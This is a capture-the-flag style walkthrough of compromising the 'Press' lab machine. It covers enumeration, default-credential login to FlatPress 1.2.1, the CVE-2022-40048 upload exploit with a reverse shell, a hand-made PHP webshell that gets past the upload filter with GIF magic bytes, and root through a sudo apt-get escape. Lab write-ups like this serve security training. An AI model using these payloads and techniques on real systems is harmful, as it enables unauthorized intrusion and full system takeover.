# press

## Initial access

Ran `autorecon` to enumerate the target:

```
sudo autorecon 192.168.139.29
```

Open ports discovered:

- **22** — SSH (OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0))
- **80** — HTTP (Apache httpd 2.4.56 ((Debian)))
  - Additional webpages:
    - `http://192.168.139.29/shop.html`
    - `http://192.168.139.29/contact.html`
    - `http://192.168.139.29/product-details.html`
    - `http://192.168.139.29/assets/`
    - `http://192.168.139.29/vendor/`
- **8089** — HTTP (Apache httpd 2.4.56 ((Debian)))
  - Additional webpages:
    - `http://192.168.139.29:8089/search.php`
    - `http://192.168.139.29:8089/contact.php`
    - `http://192.168.139.29:8089/.gitignore`
    - `http://192.168.139.29:8089/login.php`
    - `http://192.168.139.29:8089/defaults.php`
    - `http://192.168.139.29:8089/?x=feed:rss2&`
    - `http://192.168.139.29:8089/sitemap.php`
    - `http://192.168.139.29:8089/fp-plugins/`
    - `http://192.168.139.29:8089/fp-interface/`
    - `http://192.168.139.29:8089/admin/`
    - `http://192.168.139.29:8089/docs/`
    - `http://192.168.139.29:8089/setup/`

Browsed to `http://192.168.139.29` — nothing of interest found on the website.

Browsed to `http://192.168.139.29:8089` — identified as **FlatPress**, a lightweight blogging engine.

Viewed the source code of the FlatPress page and found the generator meta tag identifying the version:

```
<meta name="generator" content="FlatPress fp-1.2.1" />
```

This indicates **FlatPress version 1.2.1** is running on the target.

Searched online for FlatPress version 1.2.1 vulnerabilities — found that it is affected by **CVE-2022-40048**, a remote code execution vulnerability in the Upload File function. The vulnerability requires authentication to exploit. A proof-of-concept exploit script was located at [d2cy/CVEs](https://github.com/d2cy/CVEs).

Logged in as `admin` at `http://192.168.139.29:8089/login.php` using the common credentials `admin:password`.

Ran the CVE-2022-40048 exploit script and caught a reverse shell using `penelope`:

```
python3 exploit.py -u http://192.168.139.29:8089 -un admin -p password -f reverse_shell.php
[+] Creating Payload
[+] Payload Created
[x] Logging in
[+] Logged in successfully
[x] Uploading payload

# penelope
www-data@debian:/$ whoami
www-data
```
- The system-packaged `python3-selenium` on Debian/Ubuntu strips out the proprietary `selenium-manager` binary due to packaging policies, so it had to be replaced with the pip version before running the exploit:
	```
	sudo apt remove python3-selenium
	python3 -m pip install selenium
	```

This machine does not have a `local.txt` flag.

### Alternative Initial Access — manual webshell upload

Instead of using the automated exploit script, a PHP webshell can be manually crafted and uploaded through the FlatPress uploader. The webshell is prefixed with GIF magic bytes (`GIF89a;`) to bypass the file extension filter, then executed via the Media Manager.

```
// Craft a PHP webshell with GIF magic bytes to bypass the upload filter
$ cat simple_cmd.jpg.pHP
GIF89a;
<?php system($_REQUEST["cmd"]); ?>

// Upload shell.php through the Uploader in the FlatPress admin panel, then trigger it:
http://192.168.139.29:8089/fp-content/attachs/simple_cmd.jpg.php?cmd=id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

This delivers the same CVE-2022-40048 RCE using a manually crafted payload instead of the automated exploit script.

Credit: [Robert Ip — OSCP Practice Press (Proving Ground Practice)](https://medium.com/@robertip/oscp-practice-press-proving-ground-practice-3995cc8b2a1d)

## Privilege escalation

Uploaded `linpeas.sh` to the target for privilege escalation enumeration. Set up a Python HTTP server on the attacker machine:

```
# Host
python3 -m http.server 9001

ip a
inet 192.168.45.208/24

# Target
www-data@debian:/$ whoami
www-data

www-data@debian:/$ cd /tmp
www-data@debian:/tmp$ which wget
/usr/bin/wget

www-data@debian:/tmp$ wget http://192.168.45.208:9001/linux/enum/linpeas.sh
```

Ran `linpeas.sh` to enumerate privilege escalation vectors:

```
www-data@debian:/tmp$ chmod +x linpeas.sh
www-data@debian:/tmp$ ./linpeas.sh
```

Important findings from the output:

```
╔══════════╣ Checking 'sudo -l', sudoers files, and privileged Python paths (T1548.003)
...
User www-data may run the following commands on debian:
    (ALL) NOPASSWD: /usr/bin/apt-get
```

The `www-data` user can run `apt-get` as any user without a password. This misconfiguration was exploited using the [GTFOBins](https://gtfobins.org/gtfobins/apt-get/#shell) technique to obtain a root shell:

```
www-data@debian:/tmp$ sudo apt-get update -o APT::Update::Pre-Invoke::=/bin/sh
# whoami
root
```

Retrieved the `proof.txt` flag:

```
# cd /root
# cat proof.txt
7688231e1cb7b0f1f1e62795da44fab4
```
